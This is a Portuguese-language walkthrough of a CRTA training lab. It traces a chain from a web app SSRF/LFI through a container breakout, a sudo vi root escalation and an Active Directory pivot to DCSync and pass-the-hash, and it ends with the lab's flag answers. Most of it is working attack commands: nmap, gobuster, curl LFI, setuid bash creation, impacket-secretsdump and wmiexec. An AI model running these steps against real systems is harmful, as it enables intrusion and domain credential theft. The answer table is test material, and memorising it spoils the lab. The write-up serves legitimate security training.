# CRTA Lab Write-up — HotHost to Domain Admin

Walkthrough de um lab de treino da CRTA (CyberWarFare Labs). Cadeia web app → SSRF/LFI → container breakout → SSH → root → pivot AD → DCSync → secret.xml.

Dados sensíveis mascarados. Ambiente de lab autorizado.

## Escopo

```
172.26.10.0/24   (.1 out of scope)
Objetivo: recuperar secret.xml no DC (ent.corp)
```

## Recon

```bash
nmap -sn 172.26.10.0/24                        # host discovery -> 172.26.10.11
nmap -Pn -p- -sV -sC -T4 172.26.10.11          # full port scan
```

```
22/tcp    ssh    OpenSSH 9.6p1
8091/tcp  http   Node.js Express (HotHost)
23100/tcp http   Werkzeug/Flask
```

Portas 8091 e 23100 fora do top 100. Full scan (`-p-`) foi necessário.

## Enum web

HotHost (8091) é SPA React, retorna 200 com tamanho fixo pra qualquer rota. Fuzzing com filtro de tamanho:

```bash
gobuster dir -u http://172.26.10.11:8091 -w raft-medium-directories.txt --exclude-length 2759 -t 50
# -> /assets
```

Flask (23100) na raiz retorna:

```
Only the /fetch route with 'url' parameter is allowed.
Example: /fetch?url=file:///<location>, To Access Host files go with 'hostfs' path
```

SSRF/LFI.

## SSRF / LFI / container breakout

```bash
curl -s "http://172.26.10.11:23100/fetch?url=file:///hostfs/etc/passwd"
```

O container roda com `-v /:/hostfs:ro` (raiz do host montada). Leitura do host inteiro a partir da app. No passwd, credencial no campo GECOS:

```
app-admin:x:1000:1000:@dmin@123:/home/app-admin:/bin/bash
```

Outros achados via LFI/código-fonte:
- rota `/pug` expõe secretToken
- auth usa `jwt.decode()` (não valida assinatura)
- `HOTHOST_WEB_ADMIN_PASSWORD` na env do container (via `docker inspect` após root)
- `db-pass` em `/assets/dummy.css`

## Acesso inicial + privesc

```bash
ssh app-admin@172.26.10.11        # @dmin@123
sudo -l                            # (ALL) /usr/bin/vi
sudo /usr/bin/vi -c ':!cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' -c ':q!'
/tmp/rootbash -p                   # euid=0
```

## Pivot AD

```bash
grep -rhoE "10\.[0-9]+\.[0-9]+\.[0-9]+" /var/log/ | sort -u    # -> 10.10.10.20
curl -sI http://10.10.10.20                                     # Apache/2.4.58
curl -s http://10.10.10.20/elfinder/files/AD_Resources.txt      # creds sync_user
```

```
sync_user@ent.corp : [REDACTED]
```

DC localizado por Kerberos:

```bash
nmap -Pn -p 53,88,135,139,389,445,464,636,3268,3269 10.10.10.100 --open
# DC = 10.10.10.100 / ent.corp / ENT-DC
```

## DCSync + objetivo

```bash
impacket-secretsdump ent.corp/sync_user:'[REDACTED]'@10.10.10.100
# krbtgt:502:...:36405f88...:::
# Administrator:500:...:3d15cb...:::

impacket-wmiexec -hashes :3d15cb...e316 Administrator@10.10.10.100
type "C:\Users\Administrator\Desktop\secret.xml.txt"
```

secret.xml estava como `.txt`. Objetivo capturado.

## Flags

| # | Resposta |
|---|----------|
| 1 | 8091 |
| 2 | assets |
| 3 | [base64 db-pass] |
| 4 | [REDACTED] |
| 5 | pug |
| 6 | Monitor the system files |
| 7 | file:///hostfs/etc/passwd |
| 8 | app-admin / [REDACTED] |
| 9 | /usr/bin/vi |
| 10 | 10.10.10.20 |
| 11 | 2.4.58 |
| 12 | http://10.10.10.20/elfinder/files/AD_Resources.txt |
| 13 | [REDACTED] |
| 14 | 10.10.10.100 |
| 15 | 36405f88... |
| 16 | C:\Users\Administrator\Desktop |
| 17 | [REDACTED] |

## Notas

- full scan `-p-` sempre
- mensagem de erro da app entregou o vetor
- `-v /:/hostfs` = breakout de container
- `sudo vi` = GTFOBins privesc
- conta de sync de AD com replicação = DCSync
